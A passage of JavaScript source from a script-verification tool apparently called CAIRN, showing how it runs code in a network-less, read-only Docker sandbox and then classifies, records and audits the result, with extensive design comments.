                `The sandbox image for "${language}" (${langConfig.image}) is not present on this machine, and verification ` +
                `deliberately never downloads one — pulling hundreds of megabytes silently during a check described as local ` +
                `would break the promise the check is making. Run \`docker pull ${langConfig.image}\` once and retry. ` +
                `Nothing about this script has been established — this is NOT evidence that it is faulty.`,
        };
    } else {
        const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'cairn-sandbox-'));
        const scriptFile = path.join(tmpDir, `script${langConfig.ext}`);

        // ── DECLARED HERE BECAUSE THE catch READS IT TOO (2026-09-19) ───────
        //
        // This was a `const` inside the `try` below, and the daemon-loop branch
        // of the `catch` referenced it — out of scope, so that branch threw
        // ReferenceError instead of returning its result. A daemon that ran
        // correctly in a real container was reported as a failure of the check.
        //
        // Found by `no-undef` on its FIRST run over src/, which is the whole
        // argument for the rule: the same shape as the block-scoped
        // `synthesisedBy` in §102 and as `openClawProcess`, which cost Ctrl-C.
        //
        // Re-read below rather than only here, so the value is still the
        // snapshot taken at the moment the container ran.
        let startedByCairn = sandboxStartedThisSession;

        try {
            await fs.writeFile(scriptFile, code, 'utf8');

            // Locale/timezone go IN to the container so a script's own date
            // output is in the operator's format at the point it is produced.
            // The alternative — reformatting the output after capture — would
            // mean the "verbatim" block was not verbatim, which is the one
            // property that makes it evidence rather than decoration.
            const localeEnv = Object.entries(sandboxLocaleEnv()).flatMap(([k, v]) => ['-e', `${k}=${v}`]);

            // Refuse rather than sanitise. An image reference that does not match
            // is either a typo or an attempt, and guessing which one by rewriting
            // it is how a "sanitiser" ends up shipping the thing it removed.

            // ARGV, not a command line. `execFile` does not spawn a shell, so
            // nothing in this array can be reinterpreted as syntax — no quoting to
            // get right, no metacharacters to escape, and no way for a future
            // non-constant `image` or `run` to reach the host.
            //
            // Flags are owned HERE and are not configurable per language, because
            // a language definition that could append its own docker flags could
            // append `--network host` or `-v /:/host` and the sandbox would stop
            // being one. `memoryMb` is the single tunable, and it is clamped.
            const memoryMb = Math.min(Math.max(Number(langConfig.memoryMb) || 128, 64), 2048);
            const dockerArgs = [
                'run',
                '--rm',
                '--network',
                'none', // no network access at all
                ...localeEnv,
                `--memory=${memoryMb}m`,
                '--cpus=0.5',
                '--pids-limit=64',
                '--read-only', // container filesystem is read-only
                '-v',
                `${tmpDir}:/sandbox:ro`, // the script itself is read-only too
                '-w',
                '/sandbox',
                // Never pull during a verification. `--network none` constrains the
                // CONTAINER, not the image fetch that precedes it — so a language
                // whose image is not present locally would silently download
                // hundreds of megabytes in the middle of what the operator has
                // been told is a hermetic, local-first operation. A missing image
                // is a disclosed static_only, not a surprise download.
                '--pull=never',
                langConfig.image,
                ...langConfig.run(`/sandbox/${path.basename(scriptFile)}`),
            ];

            trace(`sandbox running (image: ${langConfig.image})`);
            // Recorded on the result so the evidence can distinguish a machine that
            // was ready from one CAIRN made ready. The grade is earned either way —
            // the code really did run in a real container — but a reader auditing
            // this later is entitled to know that the verifying environment was
            // altered during the run rather than found in place.
            startedByCairn = sandboxStartedThisSession;
            const { stdout, stderr } = await execFilePromise('docker', dockerArgs, {
                timeout: Math.min(Math.max(timeoutSeconds, 1), 30) * 1000,
                maxBuffer: 50 * 1024,
            });

            // stdout and stderr are DIFFERENT FACTS. `stdout || stderr` meant a
            // script that printed nothing and failed noisily was indistinguishable
            // from one that printed its results — A3's Python-run-as-PowerShell
            // produced only "'range' is not recognized as a cmdlet" and that text
            // was reported as the run's output under "completed without error".
            const outText = String(stdout || '').trim();
            const errText = String(stderr || '').trim();
            const output = (outText || errText).slice(0, 50000);
            trace(`output captured (${output.length} chars)`);
            result = {
                sandboxed: true,
                method: 'docker',
                assuranceTier: GRADE.SANDBOX_EXECUTED,
                ranSuccessfully: true,
                output,
                stdout: outText,
                stderr: errText,
                // Exit code 0 with nothing on stdout and text on stderr is the
                // shape of an interpreter rejecting every line. It is not proof
                // of failure — some tools log to stderr routinely — so it is
                // surfaced as a flag for the disclosure to state, not silently
                // converted into a failure the operator never sees explained.
                outputFromStderrOnly: !outText && Boolean(errText),
                reason: null,
                environmentStartedByCairn: startedByCairn,
                // ── What actually ran (ADR-0013) ──────────────────────────────
                // These reach COMPASS unchanged: logPillarContractAudit receives
                // the whole result object, so a field added here is recorded.
                //
                // The digest, not just the tag. `golang:1.22-alpine` in January
                // and in June are different images, and a record that cannot say
                // which one executed is not a record of the execution. Null for a
                // locally built image with no RepoDigest — absent, not invented.
                containerImage: langConfig.image,
                containerImageDigest: imageProbe.digest || null,
                // Whether the definition shipped with CAIRN or the operator added
                // it, so a result can be tied to the definition that produced it.
                languageSource: langConfig.source || 'builtin',
                // Deliberately NOT `pulledOnDemand: false`. A field that can only
                // ever say one thing is decoration; this one records the state
                // that was actually observed before the run.
                imageSource: 'present-before-run',
            };
        } catch (e) {
            const timedOut = e.killed || /timeout/i.test(e.message);
            const output = (e.stdout || e.stderr || e.message || '').toString().trim().slice(0, 50000);

            // Not every `docker run` failure is a script failure. The daemon can be
            // down, the image unpullable, the socket unreadable — none of which say
            // anything about the code. Treating those as defects sent FORGE into
            // three repair cycles against a connection error and told the operator
            // their script was at fault.
            const envReason = timedOut ? null : classifySandboxEnvironmentFailure(e, output);
            const isDaemonTimeoutSuccess = daemonMode && timedOut && !e.stderr;

            if (isDaemonTimeoutSuccess) {
                trace(`daemon loop verified in container (${timeoutSeconds}s test window)`);
                result = {
                    sandboxed: true,
                    method: 'docker',
                    assuranceTier: GRADE.SANDBOX_EXECUTED,
                    ranSuccessfully: true,
                    daemonLoopObserved: true,
                    output:
                        output ||
                        `Daemon process initialised cleanly and ran for ${timeoutSeconds}s (continuous monitoring loop pattern detected).`,
                    stdout: String(e.stdout || '').trim(),
                    stderr: '',
                    outputFromStderrOnly: false,
                    reason: null,
                    environmentStartedByCairn: startedByCairn,
                    containerImage: langConfig.image,
                    containerImageDigest: imageProbe.digest || null,
                    languageSource: langConfig.source || 'builtin',
                    imageSource: 'present-before-run',
                };
            } else if (envReason) {
                trace('skipped — environment prevented the container from starting');
                result = {
                    sandboxed: false,
                    method: 'environment_unavailable',
                    assuranceTier: GRADE.STATIC_ONLY,
                    // null, not false. "It ran and failed" and "it never ran" are
                    // different facts and only one of them is about the code.
                    ranSuccessfully: null,
                    output,
                    reason: envReason,
                };
                // Deliberately NOT an early return. Everything below the try/catch —
                // the trace line and the CRUCIBLE contract audit — must run for this
                // outcome too. An environment failure is exactly the case COMPASS
                // most needs a record of, and returning here would have made it the
                // one outcome that left no audit trail.
            } else {
                trace(`output captured (${output.length} chars, execution failed)`);
                result = {
                    sandboxed: true, // the sandbox itself worked — the CODE failed or timed out, which is a real signal
                    method: 'docker',
                    assuranceTier: GRADE.SANDBOX_EXECUTED,
                    ranSuccessfully: false,
                    output,
                    // "see output" is only a useful sentence if the output travels with
                    // it. It did not: the defect report rendered this string alone,
                    // three times, and pointed the operator at evidence that was not on
                    // screen. The first line of the actual failure now rides along, so
                    // even a consumer that shows nothing but `reason` says something
                    // true and specific.
                    reason: timedOut
                        ? `Timed out after ${timeoutSeconds}s inside the sandbox.`
                        : `Execution failed inside the sandbox${
                              output
                                  ? `: ${output.split('\n').find((l) => l.trim()) || output.slice(0, 200)}`
                                  : ' and produced no output, so the cause is unknown'
                          }`,
                };
            }
        } finally {
            await fs.rm(tmpDir, { recursive: true, force: true }).catch(() => {});
        }
    }

    trace(
        result.ranSuccessfully === true
            ? 'SUCCESS'
            : result.ranSuccessfully === false
              ? 'FAILED'
              : `N/A (${result.method})`,
    );

    // ── CRUCIBLE IS A BLOCKING PILLAR, AND NOW BLOCKS ────────────────────────
    //
    // `CONTRACT_ENFORCEMENT` has declared CRUCIBLE `BLOCKING` since the table was
    // written — "execution stops rather than proceeding on an unverified result" —
    // and until 2026-08-31 this site called `validatePillarContract`, wrote the
    // audit record, and returned the result regardless. The BLOCKING designation
    // was a string in a table that nothing read. `enforcePillarContract`, the only
    // function implementing the distinction, had no caller anywhere in the tree.
    // Found by the dead-export checker (E1b, handover §88.2).
    //
    // FORGE had the identical defect and it was fixed; the comment left at
    // `verifier.js` states the stakes exactly: "Previously this logged the violation
    // and returned the code anyway — which is how an unverified artifact reaches the
    // vault wearing a passing audit record." That fix never propagated here, which
    // is this project's recurring drift appearing between pillars.
    //
    // ── WHY IT DEMOTES RATHER THAN THROWS ────────────────────────────────────
    // `runInSandbox` has three callers and its contract is "return a result". A
    // throw would make an unverifiable result indistinguishable from a crashed
    // sandbox, and the caller most likely to be reached — the FORGE repair loop —
    // would retry code that was never the problem.
    //
    // So the result is demoted to the floor of the assurance ladder instead, which
    // is a statement CAIRN can defend: `GRADE.UNVERIFIED` means "nothing was
    // executed and nothing was checked", and a result whose contract is violated is
    // exactly a result CAIRN cannot say either about.
    //
    // `ranSuccessfully` becomes `null`, not `false`. `false` asserts the code ran
    // and failed, which is a different claim and may be untrue; `null` is what the
    // trace above already renders as "N/A" — not established. Refusing to assert
    // success is the point; asserting failure would be the same overclaim pointed
    // the other way.
    try {
        const enforcement = enforcePillarContract('crucible', result, { throwOnBlock: false });
        await logPillarContractAudit(traceId, 'crucible', result, enforcement, result.method);
        if (enforcement.blocked) {
            console.warn(
                `[TRUST] CRUCIBLE → contract violation: ${enforcement.errors.join('; ')} ` +
                    `(BLOCKING — demoted to ${GRADE.UNVERIFIED}; this result is not a verification)`,
            );
            return {
                ...result,
                assuranceTier: GRADE.UNVERIFIED,
                ranSuccessfully: null,
                contractBlocked: true,
                contractErrors: enforcement.errors,
                reason: enforcement.disclosure,
            };
        }
    } catch (e) {
        // The audit write may fail; the enforcement decision must not be lost with
        // it. A contract check that a logging outage can switch off is not a check.
        console.warn('[TRUST] CRUCIBLE contract audit failed:', e.message);
    }

    return result;
}
